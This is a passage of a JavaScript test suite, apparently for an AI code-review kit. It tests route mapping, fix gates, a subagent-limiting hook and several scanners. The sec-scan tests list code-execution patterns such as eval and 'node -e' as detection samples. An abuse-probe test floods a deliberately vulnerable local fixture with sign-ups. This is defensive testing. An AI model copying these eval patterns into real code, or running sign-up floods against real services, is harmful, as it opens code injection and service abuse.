  assert.equal(run('collect.mjs', r, '--to', 'typo').code, 2); const t = dir({ 'a.ts': 'const a = () => db.transaction(async (tx) => {\n  return db.query.users.findFirst();\n});' }); assert.equal(run('tx-scan.mjs', t, '--json').json().found[0].hits[0].kind, 'client');
});

test('round two: nested and guarded React routes, route folders, built output, strings after ?, and feature numbers', () => {
  const map = (files) => Object.fromEntries(run('feature-map.mjs', dir(files), '--json').json().features.map((f) => [f.name, f.screens.map((s) => s.name)])); const page = (n) => `export default function ${n}() { return <p/>; }`; const c = (n, x = '<p/>') => `export const ${n} = () => ${x};`;
  const rr = map({ 'index.html': '<title>App</title>', 'src/App.tsx': 'import { Layout } from "./Layout"; import { Home } from "./Home"; import { Orders } from "./Orders"; import { RequireAuth } from "./RequireAuth"; const A = () => <Routes><Route path="/" element={<Layout/>}><Route index element={<Home/>}/><Route path="orders" element={<RequireAuth><Orders/></RequireAuth>}/></Route></Routes>;', 'src/Layout.tsx': c('Layout', '<AccountMenuDialog/>'), 'src/Home.tsx': c('Home', '<HelloDialog/>'), 'src/Orders.tsx': c('Orders', '<RefundDialog/>'), 'src/RequireAuth.tsx': c('RequireAuth') });
  assert.ok(rr.Home.includes('Hello dialog')); assert.ok(rr.Orders.includes('Refund dialog')); assert.equal(rr['Screens no route leads to'], undefined); assert.ok(rr['App frame and shared pieces'].includes('Account menu dialog'));
  const rm = map({ 'app/root.tsx': page('Root'), 'app/routes/orders/route.tsx': page('Orders'), 'app/routes/orders/OrderTable.tsx': page('OrderTable') }); assert.deepEqual(Object.values(rm).flat().filter((n) => /table/i.test(n)), []); const nx = map({ 'app/routes/page.tsx': page('RoutesPage'), 'app/routes/RouteMap.tsx': page('RouteMap') }); assert.deepEqual(Object.keys(nx), ['Routes']);
  const built = map({ 'app/src/pages/settings.tsx': page('SettingsPage'), 'app/dist/index.html': '<title>Built</title>', 'android/app/build/x/report.html': '<title>Report</title>' }); assert.ok(!Object.values(built).flat().some((n) => /Built|Report/.test(n))); assert.ok(map({ 'app/page.tsx': 'export default function P() { return <><input accept={a ? "image/*" : "video/mp4"}/><CropDialog/>{/* x */}</>; }' }).Home.includes('Crop dialog'));
  const d = dir({ 'app/alpha/page.tsx': page('A'), 'app/beta/page.tsx': page('B') }); const ids = () => Object.fromEntries(run('feature-map.mjs', d, '--json').json().features.map((f) => [f.name, f.id])); const beta = ids().Beta; rmSync(join(d, 'app', 'beta'), { recursive: true }); ids(); mkdirSync(join(d, 'app', 'gamma')); writeFileSync(join(d, 'app/gamma/page.tsx'), page('G')); assert.notEqual(ids().Gamma, beta);
  const e = dir({ 'x.txt': '' }); run('feature-map.mjs', e); assert.equal(run('feature-map.mjs', e, 'add', 'Orders', '--name', 'List').code, 0);
});

test('round three: every way to write a path, main has the last word, index files, redirects, apostrophes, two frameworks', () => {
  const d = dir({ 'apps/web/a.js': '1', 'packages/shared/p.js': 'secretKey123' }); const g = (...a) => execFileSync('git', ['-C', d, '-c', 'user.name=t', '-c', 'user.email=t@example.com', ...a], { stdio: 'pipe' }); g('init', '-q'); g('add', '-A'); g('commit', '-qm', 'x'); const app = join(d, 'apps', 'web'), r = join(app, '.buggie', 'r'); for (const f of ['fixes', 'agents', 'skeptic']) mkdirSync(join(r, f), { recursive: true });
  for (const file of ['packages/shared/p.js', '../../packages/shared/p.js', join(d, 'packages/shared/p.js')]) { writeFileSync(join(r, 'fixes', 'u.json'), JSON.stringify({ unit: 'u', files_touched: [], handed_off: [{ to: 'x', file, gone: 'secretKey123' }] })); assert.equal(run('fix-gate.mjs', 'handoffs', app, '--run', r).code, 1, file); }
  writeFileSync(join(r, 'agents', 'A.json'), '[{"id":"A1","severity":"HIGH","claim":"x"},{"id":"P01","type":"PROMISE"}]'); writeFileSync(join(r, 'agents', 'B.json'), '[{"id":"P01","type":"PROMISE"}]'); const low = '[{"id":"A1","verdict":"UPHELD","severity_adjustment":"lower"}]'; for (const k of ['K1', 'K2']) writeFileSync(join(r, 'skeptic', k + '.json'), low); writeFileSync(join(r, 'skeptic', 'main.json'), low.replace('lower', 'none')); assert.equal(run('run-kit.mjs', 'verdicts', r).code, 0); assert.equal(JSON.parse(readFileSync(join(r, 'verified', 'A.json'), 'utf8'))[0].severity, 'HIGH');
  const map = (files) => Object.fromEntries(run('feature-map.mjs', dir(files), '--json').json().features.map((f) => [f.name, f.screens.filter((s) => !s.na).map((s) => s.name)])); const c = (n, x) => `export const ${n} = () => ${x};`, page = (n) => `export default function ${n}() { return <p/>; }`;
  const m = map({ 'src/App.tsx': 'import { Orders, Team } from "./s"; const A = () => <Routes><Route path="/o" element={<Navigate to="/orders"/>}/><Route path="/orders" element={<Orders side={<Filters/>}/>}/><Route path="/help" element={<p>Don\'t panic</p>}/><Route path="/team" element={<Team/>}/></Routes>;', 'src/s/index.ts': 'export { Orders } from "./Orders"; export * from "./Team";', 'src/s/Orders.tsx': c('Orders', '<OrdersDialog/>'), 'src/s/Team.tsx': c('Team', '<TeamDialog/>') }); assert.deepEqual([m.Orders, m.Team, m.O], [['Orders', 'Orders dialog'], ['Team', 'Team dialog'], undefined]); assert.ok(m.Help);
  assert.deepEqual(Object.keys(map({ 'apps/web/app/x/page.tsx': page('XPage'), 'apps/admin/app/routes/orders.tsx': page('Orders') })).sort(), ['Orders', 'X']); const v1 = Object.keys(map({ 'app/routes/index.tsx': page('Index'), 'app/routes/admin/users.tsx': page('Users') })); assert.ok(v1.includes('Home') && v1.includes('Admin'), v1.join()); assert.ok(Object.keys(map({ 'app/routes.ts': 'export default flatRoutes()', 'app/routes/orders.tsx': page('Orders') })).includes('Orders'));
  assert.ok(map({ 'app/page.tsx': '// shared with components/*\nexport default function P() { return <><CropDialog/>{/* x */}</>; }' }).Home.includes('Crop dialog'));
});

test('round four: routes written as objects, custom route tags, file routes in code, and a router it cannot read', () => {
  const map = (files) => { const r = run('feature-map.mjs', dir(files), '--json'); return { code: r.code, ...Object.fromEntries(r.json().features.map((f) => [f.name, f.screens.filter((s) => !s.na).map((s) => s.name)])) }; }; const c = (n, x = '<p/>') => `export const ${n} = () => ${x};`; const parts = { 'index.html': '<title>Shop</title>', 'src/Orders.tsx': c('Orders', '<OrdersDialog/>'), 'src/Team.tsx': c('Team', '<TeamDialog/>'), 'src/Layout.tsx': c('Layout', '<AccountDialog/>'), 'src/Guard.tsx': c('Guard'), 'src/Bills.tsx': c('Bills', '<BillsDialog/>') }; const im = 'import { Orders } from "./Orders"; import { Team } from "./Team"; import { Layout } from "./Layout"; import { Guard } from "./Guard";';
  const o = map({ ...parts, 'src/App.tsx': `${im} const r = createBrowserRouter([{ path: "/", element: <Layout/>, errorElement: <Oops/>, children: [{ index: true, element: <p>Hi, don't panic</p> }, { path: "o", element: <Navigate to="/orders"/> }, { path: "orders", Component: Orders }, { path: "team", loader: async () => { const a = { b: 1 }; return a; }, element: <Guard><Team side={<Filters/>}/></Guard>, errorElement: <Oops/> }, { path: "bills", lazy: () => import("./Bills") }] }]);` });
  assert.deepEqual([o.Orders, o.Team, o.Bills, o.O], [['Orders', 'Orders dialog'], ['Team', 'Team dialog'], ['Bills', 'Bills dialog'], undefined]); assert.ok(o.Home); assert.equal(o['Screens no route leads to'], undefined); assert.ok(o['App frame and shared pieces'].includes('Account dialog'));
  assert.deepEqual(map({ ...parts, 'src/App.tsx': `${im} const s = useState<AppRoute>(); const A = () => <Switch><PrivateRoute path="/orders" component={Orders}/><Route path="/team"><Team/></Route></Switch>;` }).Orders, ['Orders', 'Orders dialog']);
  const t = map({ 'index.html': '<title>Shop</title>', 'src/routes/orders.$id.tsx': 'export const Route = createFileRoute("/orders/$id")({ component: Order });\nfunction Order() { return <RefundDialog/>; }', 'src/routes/_in.tsx': 'export const Route = createFileRoute("/_in")({ component: In });' }); assert.ok(t.Orders.includes('Refund dialog')); assert.equal(t.code, 0);
  assert.equal(map({ 'index.html': '<title>Shop</title>', 'src/main.tsx': 'import { start } from "my-router"; start();' }).code, 1); assert.equal(map({ 'index.html': '<title>Shop</title>', 'src/main.tsx': 'render(<App/>);' }).code, 0, 'one screen and no router is fine'); assert.ok(map({ 'app/guide/page.mdx': '# Guide' }).Guide);
});

test('round four: a waiver the script made goes when its reason goes; one a person made stays', () => {
  const two = 'import { Pay } from "@/components/Pay"; export default function P() { return <Pay/>; }'; const d = dir({ 'src/app/aaa/page.tsx': two, 'src/app/bbbb/page.tsx': two, 'src/components/Pay.tsx': 'export const Pay = () => <><PayDialog/><OldDialog/></>;' }); const row = (n) => run('feature-map.mjs', d, '--json').json().features.find((f) => f.name === 'Bbbb').screens.find((s) => s.name === n); assert.match(row('Pay dialog').na, /judged there/); assert.equal(run('feature-map.mjs', d, 'na', row('Old dialog').id, '--why', 'switched off for everyone').code, 0);
  writeFileSync(join(d, 'src/app/aaa/page.tsx'), 'export default function P() { return <p/>; }'); assert.equal(row('Pay dialog').na, undefined); assert.equal(row('Old dialog').na, 'switched off for everyone');
});

test('round four: a finding with a title is judged like any other, and work that never happened keeps the round open', () => {
  const d = dir({ 'a.js': 'await audit(user);\n', 'b.js': '1\n', 'c.js': '1\n' }); const g = (...a) => execFileSync('git', ['-C', d, '-c', 'user.name=t', '-c', 'user.email=t@example.com', ...a], { stdio: 'pipe' }); g('init', '-q'); g('add', '-A'); g('commit', '-qm', 'x'); const r = join(d, '.buggie', 'r'); for (const f of ['fixes', 'review', 'agents', 'skeptic']) mkdirSync(join(r, f), { recursive: true });
  writeFileSync(join(r, 'agents', 'S1.json'), '[{"id":"F1","severity":"CRITICAL","title":"anyone can delete"},{"id":"F2","severity":"CRITICAL","title":"never judged"}]'); writeFileSync(join(r, 'skeptic', 'K.json'), '[{"id":"F1","verdict":"UPHELD"}]'); const v = run('run-kit.mjs', 'verdicts', r); assert.equal(v.code, 1); assert.match(v.out, /NOT JUDGED: F2/); writeFileSync(join(r, 'agents', 'U1.json'), '[{"id":"F1","severity":"LOW","claim":"icon off"}]'); assert.equal(run('run-kit.mjs', 'verdicts', r).code, 2);
  const gate = (c) => run('fix-gate.mjs', c, d, '--run', r, '--base', 'HEAD'); const fix = (o) => writeFileSync(join(r, 'fixes', 'u1.json'), JSON.stringify({ unit: 'u1', fixer: 'x', files_touched: ['b.js'], ...o })); writeFileSync(join(d, 'b.js'), '2\n'); fix({}); const id = gate('split').out.match(/diff (\w+)/)[1]; writeFileSync(join(r, 'review', 'u1.r1.json'), JSON.stringify([{ type: 'COVERAGE', diff: id, agent_id: 'y' }])); assert.equal(gate('check').code, 0, gate('check').out);
  fix({ files_touched: ['b.js', 'c.js'] }); assert.equal(gate('check').code, 1); assert.match(gate('check').out, /NOT CHANGED {2}c\.js/); fix({ handed_off: [{ to: 'x', file: 'a.js', look_for: 'await audit(user)' }] }); assert.match(gate('check').out, /MISSING.*already there/); fix({ handed_off: [{ to: 'x', file: 'a.js', gone: 'neverWasHere' }] }); assert.equal(gate('check').code, 1);
});

test('round five: a renamed file closes, an API router is not a page router, a row added by hand clears the warning, Vue layouts', () => {
  const d = dir({ 'old.js': 'line one\nline two\nline three\n' }); const g = (...a) => execFileSync('git', ['-C', d, '-c', 'user.name=t', '-c', 'user.email=t@example.com', ...a], { stdio: 'pipe' }); g('init', '-q'); g('add', '-A'); g('commit', '-qm', 'x'); g('mv', 'old.js', 'new.js'); const r = join(d, '.buggie', 'r'); for (const f of ['fixes', 'review']) mkdirSync(join(r, f), { recursive: true }); writeFileSync(join(r, 'fixes', 'u1.json'), JSON.stringify({ unit: 'u1', fixer: 'x', files_touched: ['old.js', 'new.js'] })); const gate = (c) => run('fix-gate.mjs', c, d, '--run', r, '--base', 'HEAD'); const id = gate('split').out.match(/diff (\w+) +2 files/)[1]; writeFileSync(join(r, 'review', 'u1.r1.json'), JSON.stringify([{ type: 'COVERAGE', diff: id, agent_id: 'y' }])); assert.equal(gate('check').code, 0, gate('check').out);
  assert.equal(run('feature-map.mjs', dir({ 'index.html': '<title>Notes</title>', 'server.js': 'import router from "./router.js"; if (location.pathname) x();' })).code, 0); const u = dir({ 'index.html': '<title>Shop</title>', 'src/main.tsx': 'import { start } from "my-router"; start();' }); assert.equal(run('feature-map.mjs', u).code, 1); run('feature-map.mjs', u, 'add', 'Orders', '--name', 'List'); assert.equal(run('feature-map.mjs', u).code, 0);
  const v = Object.fromEntries(run('feature-map.mjs', dir({ 'index.html': '<title>App</title>', 'src/router.ts': 'export const r = createRouter({ routes: [{ path: "/", component: () => import("./Layout.vue"), children: [{ path: "", component: () => import("./Home.vue") }, { path: "orders", component: () => import("./Orders.vue") }] }] });', 'src/Layout.vue': '<template><AccountDialog/></template>', 'src/Home.vue': '<template><HelloDialog/></template>', 'src/Orders.vue': '<template><RefundDialog/></template>' }), '--json').json().features.map((f) => [f.name, f.screens.map((s) => s.name)])); assert.ok(v.Home.includes('Hello dialog') && v.Orders.includes('Refund dialog') && v['App frame and shared pieces'].includes('Account dialog'), JSON.stringify(v)); assert.equal(v['Screens no route leads to'], undefined);
});

test('slop-scan: the "less on the screen" tells are found, stay MED, and leave ordinary code alone', () => {
  const ids = ['sparkle-icon', 'separator-chars', 'decorative-chars', 'zero-numbering', 'invented-stats', 'slogan-copy', 'selection-weight', 'live-pulse', 'smoothed-chart'];
  const bad = dir({ 'src/a.tsx': ['<IconSparkles size={16} />', '<p>{owner} · {date}</p>', '<h2>§ Terms</h2>', '<span>01</span>', '<b>6,545+ happy customers</b>', '<h1>Built for teams, not committees</h1>', "<a className={isActive ? 'font-semibold' : ''}>x</a>", '<i className="animate-ping" />', '<Line type="monotone" dataKey="v" />'].join('\n') });
  const b = run('slop-scan.mjs', bad, '--json'); assert.deepEqual(b.json().findings.map((f) => f.id).filter((i) => ids.includes(i)).sort(), [...ids].sort()); assert.equal(b.code, 0, 'MED tells never fail a build');
  const good = dir({ 'src/b.tsx': ['<title>Invoice 204 · App</title>', 'type A = Array<string> | null; const f = (x: Map<string, B> | C) => x > 1 || y;', '<p>{a || b}</p>', '<time>01:30</time>', '<td>1,204</td>', '<p>Card number, not the CVC</p>', "<a className={isActive ? 'bg-brand' : 'font-medium'}>x</a>", '<li>First</li>', '<Line type="linear" dataKey="v" />'].join('\n') });
  assert.deepEqual(run('slop-scan.mjs', good, '--json').json().findings.map((f) => f.id), []);
});

test('rules-watch: quiet when nothing changed, shows new rules, records them, survives rewritten history and a missing repo', () => {
  const d = dir({ 'r/SKILL.md': '- Rule one\n' }), r = join(d, 'r'), f = join(d, 'sources.json');
  const g = (...a) => execFileSync('git', ['-C', r, '-c', 'user.name=t', '-c', 'user.email=t@example.com', ...a], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] }).trim();
  const save = () => { g('add', '-A'); g('commit', '-qm', 'x'); return g('rev-parse', 'HEAD'); }, watch = (...a) => run('rules-watch.mjs', ...a, '--sources', f), list = (reviewed, url = r) => writeFileSync(f, JSON.stringify({ sources: [{ name: 'a/b', url, reviewed }] }));
  g('init', '-q'); const one = save(); list(one); assert.equal(watch('check').code, 0);
  writeFileSync(join(r, 'SKILL.md'), '- Rule one\n- Rule\u200b two\n'); const two = save(); const w = watch('check'); assert.equal(w.code, 3); assert.match(w.out, /\+- Rule two/); assert.ok(w.out.includes(two));
  assert.equal(watch('check').code, 3, 'looking is not working them in'); assert.equal(watch('done', 'a/b', 'f'.repeat(40)).code, 2, 'a commit that does not exist'); assert.equal(watch('check').code, 3);
  assert.equal(watch('done', 'a/b', two).code, 0); assert.equal(watch('check').code, 0);
  list('e'.repeat(40)); const all = watch('check'); assert.equal(all.code, 3); assert.match(all.out, /rewritten[\s\S]*\+- Rule one/);
  list(one, join(d, 'gone')); assert.equal(watch('check').code, 2);
});

test('collect: a hand-back is an answer, and --status tells finished, working, resumed and silent apart', () => {
  const line = (type, ...content) => JSON.stringify({ type, message: { content } }); const back = line('assistant', { type: 'tool_use', name: 'SubagentHandback', input: { message: '[{"id":"S1-01","severity":"HIGH","claim":"x"},{"type":"COVERAGE"}]' } }) + '\n' + line('user', { type: 'tool_result', content: 'delivered' });
  const busy = line('assistant', { type: 'tool_use', name: 'Bash', input: {} }); const d = dir({ 'agent-a1.jsonl': back, 'agent-b2.jsonl': busy, 'agent-c3.jsonl': `${back}\n${line('user', { type: 'text', text: 'One more thing.' })}`, 'agent-d4.jsonl': busy }); const r = dir(); const old = new Date(Date.now() - 20 * 60000); utimesSync(join(d, 'agent-d4.jsonl'), old, old);
  const c = run('collect.mjs', r, 'S1=a1', '--transcripts', d); assert.equal(c.code, 0); assert.match(c.out, /S1: 1 HIGH/);
  run('collect.mjs', r, 'B=b2', 'C=c3', '--transcripts', d); run('collect.mjs', r, 'K1=d4', '--to', 'skeptic', '--transcripts', d);
  const s = run('collect.mjs', r, '--status', '--transcripts', d); assert.equal(s.code, 1); assert.match(s.out, /S1: finished/); assert.match(s.out, /B: working/); assert.match(s.out, /C: working/); assert.match(s.out, /skeptic\/K1: SILENT for 20 min/); assert.match(s.out, /2 working, 1 silent/);
  assert.equal(run('collect.mjs', r, '--status', '--silent', '30', '--transcripts', d).code, 0);
});

test('ultra: never more than three agents at once', async () => {
  const src = readFileSync(join(S, '..', 'workflows', 'ultra.mjs'), 'utf8').replace('export const meta', 'const meta'); let now = 0, peak = 0, calls = 0; const f = (i) => ({ type: 'BUG', severity: 'HIGH', confidence: 'PROBABLE', category: 'x', file: 'a.ts', anchor: `f${i}`, claim: `c${i}`, evidence: 'e' });
  const agent = async (_p, o) => { calls++; peak = Math.max(peak, ++now); await new Promise((r) => setTimeout(r, 2)); now--; if (o.label === 'fails') throw new Error('agent died'); if (o.phase === 'Verify') return { verdict: 'UPHELD', reason: 'r', evidence: 'e' }; if (o.label === 'twins:signatures') return { signatures: [] }; if (o.phase === 'Completeness') return { gaps: [], dry: true }; return { findings: [f(1), f(2)], coverage: { covered: [], skipped: [], depth: [] } }; };
  const parallel = (fs) => Promise.all(fs.map((x) => x().catch(() => null))); const pipeline = (items, ...steps) => Promise.all(items.map(async (it) => { try { let v = it; for (const s of steps) v = await s(v, it); return v; } catch { return null; } }));
  const roster = [...Array(8)].map((_, i) => ({ agent: 'a', brief: 'b', files: 'c', label: i === 2 ? 'fails' : `u${i}` })); const AsyncFunction = (async () => {}).constructor;
  const out = await new AsyncFunction('args', 'agent', 'parallel', 'pipeline', 'log', 'phase', 'budget', src)({ roster }, agent, parallel, pipeline, () => {}, () => {}, {}); assert.equal(peak, 3); assert.ok(calls > 40); assert.equal(out.findings.length, 14); assert.equal(out.converged, true);
});

test('usage: totals and running commands are reported, and secrets on a command line are masked', async () => {
  const c = spawn(process.execPath, ['-e', 'const e=Date.now()+15000;while(Date.now()<e);', '--', 'buggie-usage-test', '--token=FAKE123']); try { await new Promise((r) => setTimeout(r, 300)); const u = run('usage.mjs'); assert.equal(u.code, 0); assert.match(u.out, /Whole machine: CPU \d+% \| GPU .* \| RAM [\d.]+ of [\d.]+ GB/); assert.doesNotMatch(u.out, /FAKE123/); } finally { c.kill(); }
  assert.equal(mask('x --token=FAKE1 --password FAKE2 https://me:pw@host/'), 'x --token=*** --password *** https://***@host/');
});

const crew = (env, input, ...args) => new Promise((res) => { const c = spawn(process.execPath, [join(S, 'crew-hook.mjs'), ...args], { env: { ...process.env, ...env } }); let out = '', err = ''; c.stdout.on('data', (d) => (out += d)); c.stderr.on('data', (d) => (err += d)); c.on('close', (code) => res({ code, out, err, json: () => JSON.parse(out) })); c.stdin.end(input ? JSON.stringify({ session_id: 's1', ...input }) : ''); });
const crewSetup = () => { const d = dir({ 't/s1/subagents/agent-old1.jsonl': '{}\n', 'home/.claude/settings.json': '{}' }); const env = { BUGGIE_CREW_DIR: join(d, 'crew'), HOME: join(d, 'home'), USERPROFILE: join(d, 'home') }; const tp = join(d, 't', 's1.jsonl');
  return { d, env, h: (hook_event_name, x = {}) => crew(env, { hook_event_name, transcript_path: tp, cwd: d, ...x }), pre: (n, tool_name = 'Agent', tool_input = { description: `job ${n}` }) => crew(env, { hook_event_name: 'PreToolUse', transcript_path: tp, tool_name, tool_use_id: `u${n}`, tool_input }) }; };
const denied = (r) => (r.out ? r.json().hookSpecificOutput?.permissionDecision === 'deny' : false);

test('crew-hook: six launches in one message give exactly three; a finished, failed or stopped one gives its place back', async () => {
  const { h, pre, env } = crewSetup(); assert.equal((await Promise.all([1, 2, 3, 4, 5, 6].map((n) => pre(n)))).filter(denied).length, 3);
  for (const id of ['a1', 'a2', 'a3']) await h('SubagentStart', { agent_id: id, agent_type: 'Explore' });
  const no = await pre(7); assert.ok(denied(no), 'start takes over the place of the launch, not a second one'); assert.match(no.out, /a1 \| Explore/);
  await h('SubagentStop', { agent_id: 'a1' }); assert.ok(!denied(await pre(8))); assert.ok(denied(await pre(9)));
  await h('PostToolUseFailure', { tool_name: 'Agent', tool_use_id: 'u8' }); await h('PostToolUse', { tool_name: 'TaskStop', tool_use_id: 'x', tool_input: { task_id: 'a2' } }); assert.ok(!denied(await pre(10))); assert.ok(!denied(await pre(11))); assert.ok(denied(await pre(12)));
  assert.match((await crew(env, null, 'free', 's1', 'a3')).out, /^freed a3/); assert.ok(!denied(await pre(13)));
});

test('crew-hook: resuming a stopped subagent counts, a message to a working one or to another session does not; a workflow runs alone', async () => {
  const { h, pre } = crewSetup(); for (const id of ['a1', 'a2', 'a3']) await h('SubagentStart', { agent_id: id, agent_type: 'x' });
  assert.ok(denied(await pre(1, 'SendMessage', { to: 'old1' }))); assert.ok(!denied(await pre(2, 'SendMessage', { to: 'a1' }))); assert.ok(!denied(await pre(3, 'SendMessage', { to: 'other session' })));
  await h('Stop', { background_tasks: [{ id: 'a1', type: 'subagent' }], session_crons: [] }); assert.ok(denied(await pre(4, 'Workflow', {})), 'not beside a subagent'); await h('SubagentStop', { agent_id: 'a1' }); assert.ok(!denied(await pre(5, 'Workflow', {})));
});

test('crew-hook: asks for the check only while subagents work without one, and never in a loop', async () => {
  const { h } = crewSetup(); const bg = [{ id: 'a1', type: 'subagent', agent_type: 'x' }, { id: 'sh', type: 'shell' }]; const stop = (x) => h('Stop', { background_tasks: bg, session_crons: [], ...x });
  const r = await stop(); assert.equal(r.json().decision, 'block'); assert.match(r.json().reason, /\*\/3 \* \* \* \*/); assert.match(r.json().reason, /\[crew-check\] Run: node ".*crew-hook\.mjs" status s1/);
  assert.equal((await stop({ stop_hook_active: true })).out, ''); assert.ok((await stop()).out); assert.equal((await stop()).out, '', 'gives up after two');
  for (const prompt of ['[crew-check] x', '[task-cleanup] Run: node task-cap.mjs']) assert.equal((await stop({ session_crons: [{ prompt }] })).out, '');
  assert.equal((await h('Stop', { background_tasks: [{ id: 'sh', type: 'shell' }], session_crons: [] })).out, '', 'a server alone is not a crew');
});

test('crew-hook: reports with usage during a long turn, stays quiet beside a hook that already does, and never blocks when it breaks', async () => {
  const { d, env, h } = crewSetup(); await h('SubagentStart', { agent_id: 'a1', agent_type: 'Explore' }); assert.equal((await h('PostToolBatch')).out, '', 'not before three minutes');
  const f = join(d, 'crew', 's1.json'); const age = () => { const s = JSON.parse(readFileSync(f, 'utf8')); s.reported = Date.now() - 4 * 60000; s.slots.a1.at = Date.now() - 9 * 60000; writeFileSync(f, JSON.stringify(s)); }; age();
  assert.equal((await h('PostToolBatch', { agent_id: 'a1' })).out, '', 'not inside a subagent'); const t = (await h('PostToolBatch')).json().hookSpecificOutput.additionalContext; assert.match(t, /1 of 3 subagents working/); assert.match(t, /quiet 9 min \| SILENT/); assert.match(t, /Whole machine: CPU/); assert.equal((await h('PostToolBatch')).out, '', 'once per three minutes');
  age(); writeFileSync(join(d, 'home/.claude/settings.json'), '{"hooks":{"PreToolUse":[{"hooks":[{"command":"node task-cap.mjs"}]}]}}'); assert.equal((await h('PostToolBatch')).out, '');
  assert.match((await crew(env, null, 'status', 's1')).out, /a1 \| Explore/); const c = spawn(process.execPath, [join(S, 'crew-hook.mjs')]); c.stdin.end('not json'); assert.equal(await new Promise((r) => c.on('close', r)), 0);
});

test('buggie.md: declares the crew hook for every event it needs, and it parses', () => {
  const s = readFileSync([join(S, '..', 'buggie.md'), join(S, '..', '..', 'commands', 'buggie.md')].find(existsSync), 'utf8').replace(/\r\n/g, '\n'); const fm = s.slice(4, s.indexOf('\n---\n', 4)); for (const e of ['PreToolUse', 'PostToolUse', 'PostToolUseFailure', 'SubagentStart', 'SubagentStop', 'PostToolBatch', 'Stop']) assert.match(fm, new RegExp(`\\n  ${e}:\\n    - (matcher: "[^"]+"\\n      )?hooks:\\n        - type: command\\n          command: 'node "\\$HOME/\\.claude/buggie/scripts/crew-hook\\.mjs"'`), e);
});

test('crew-hook: the place passes from launch to agent in either order, and a subagent that ended without SubagentStop frees it', async () => {
  const { d, h, pre } = crewSetup(); for (const n of [1, 2, 3]) { await pre(n); await h('PostToolUse', { tool_name: 'Agent', tool_use_id: `u${n}`, tool_response: { status: 'async_launched', agentId: `b${n}` } }); } const no = await pre(4); assert.ok(denied(no), 'between PostToolUse and SubagentStart'); assert.match(no.out, /b1 \| .* \| job 1/);
  for (const n of [1, 2, 3]) await h('SubagentStart', { agent_id: `b${n}`, agent_type: 'x' }); assert.ok(denied(await pre(5)));
  const say = (id, ...ls) => writeFileSync(join(d, `t/s1/subagents/agent-${id}.jsonl`), ls.map((l) => JSON.stringify(l)).join('\n') + '\n'); const u = { type: 'user', message: { content: 'do it' } }, a = { type: 'assistant', message: { stop_reason: 'end_turn', content: [{ type: 'text', text: 'done' }] } };
  const call = (name) => ({ type: 'assistant', message: { stop_reason: 'tool_use', content: [{ type: 'tool_use', id: 't9', name, input: {} }] } }), res = { type: 'user', message: { content: [{ type: 'tool_result', tool_use_id: 't9', content: 'ok' }] } };
  await new Promise((r) => setTimeout(r, 30)); say('b1', u, a, u); say('b2', u, call('Bash'), res); say('b3', u, call('Bash')); assert.ok(denied(await pre(6)), 'resumed, or in the middle of work');
  say('b1', u, a); say('b2', u, call('SubagentHandback'), res); assert.ok(!denied(await pre(7))); assert.ok(!denied(await pre(8))); assert.ok(denied(await pre(9)));
});

test('sec-scan: code run inside the app and an open sign-up are found; ordinary commands, tests and comments are not', () => {
  const ids = (files) => run('sec-scan.mjs', dir(files), '--json').json().findings.filter((f) => ['runs-code', 'open-signup'].includes(f.id)).map((f) => [f.id, f.severity, f.evidence]);
  assert.deepEqual(ids({ 'api/a.mjs': "import vm from 'node:vm';" }), [['runs-code', 'HIGH', 'api/a.mjs:1']]);
  for (const bad of ["execFile('node', ['-e', code])", "spawn(process.execPath, ['-e', code])", 'exec(`python3 -c "${code}"`)', 'const f = new Function(code)', 'eval(code)']) assert.equal(ids({ 'server/x.js': bad })[0]?.[0], 'runs-code', bad);
  for (const fine of ["execFile('git', ['log'])", "spawn('node', ['worker.js'])", '// eval(code)', 'page.eval(code)', 'await redis.eval(script)', "const m = re.exec(text)"]) assert.deepEqual(ids({ 'server/x.js': fine }), [], fine);
  assert.deepEqual(ids({ 'tests/x.js': 'eval(code)', 'public/ocr/worker.min.js': 'new Function(a)' }), []); assert.deepEqual(ids({ 'src/app/api/quiz/signup/route.ts': 'export async function POST(req) { if (!who) return fail(401); }' }), [], 'an answer from somebody already signed in');
  const route = { 'src/app/api/signup/route.ts': 'export async function POST(req) { return Response.json({}); }' }; assert.deepEqual(ids(route), [['open-signup', 'MEDIUM', 'src/app/api/signup/route.ts']]);
  assert.deepEqual(ids({ ...route, 'src/middleware.ts': 'await ratelimit.limit(ip)' }), []); assert.equal(ids({ ...route, 'src/middleware.ts': '// TODO rate limit' }).length, 1, 'a limit in a comment limits nothing');
});

test('abuse-probe: shows the break-in fixture has no ceiling, stays quiet on a guarded app, and only talks to this machine', async () => {
  const fx = join(HERE, '..', 'fixtures', 'e21-free-account-break-in'), port = await freePort(), at = `http://127.0.0.1:${port}`; const app = spawn(process.execPath, ['server.mjs'], { cwd: fx, env: { ...process.env, PORT: port, MODEL_KEY: 'canary-123' }, stdio: 'ignore' });
  const probe = (base, ...a) => new Promise((done) => { const p = spawn(process.execPath, [join(S, 'abuse-probe.mjs'), '--signup', `${base}/api/signup`, '--use', `${base}/api/chat`, '--allowance', '15', '--json', ...a]); let s = ''; p.stdout.on('data', (c) => { s += c; }); p.on('close', (code) => done({ code, ...JSON.parse(s) })); });
  const guarded = createServer((req, res) => { const say = (n, b) => { res.writeHead(n, { 'content-type': 'application/json' }); res.end(JSON.stringify(b)); }; req.resume(); if (req.url === '/api/signup') return made.accounts >= 3 ? say(429, {}) : say(200, { token: String(++made.accounts) }); return made.uses >= 15 ? say(429, {}) : (made.uses++, say(200, {})); }); const made = { accounts: 0, uses: 0 }; await new Promise((r) => guarded.listen(0, '127.0.0.1', r));
  try { for (let i = 0; i < 100; i++) { try { await fetch(at); break; } catch { await new Promise((r) => setTimeout(r, 100)); } }
    const bad = await probe(at, '--accounts', '20'); assert.equal(bad.code, 1); assert.equal(bad.accounts, 20); assert.equal(bad.burst.allowed, 15); assert.deepEqual(bad.problems.map((p) => p.id), ['unlimited-signups', 'allowance-multiplies']);
    const good = await probe(`http://127.0.0.1:${guarded.address().port}`); assert.equal(good.code, 0, JSON.stringify(good)); assert.equal(good.accounts, 3); assert.equal(good.spoofed, 0);
    assert.equal((await fetch(`${at}/api/signup`, { method: 'POST', body: 'null' })).status, 200, 'an odd body must not stop the app: that is not one of the planted faults');
    // The planted faults really fire, and the look-alike doesn't.
    const post = async (p, b, t) => { const r = await fetch(at + p, { method: 'POST', headers: { authorization: `Bearer ${t}` }, body: JSON.stringify(b) }); return r.json(); }; const { token } = await post('/api/signup', { email: 'a@example.test' });
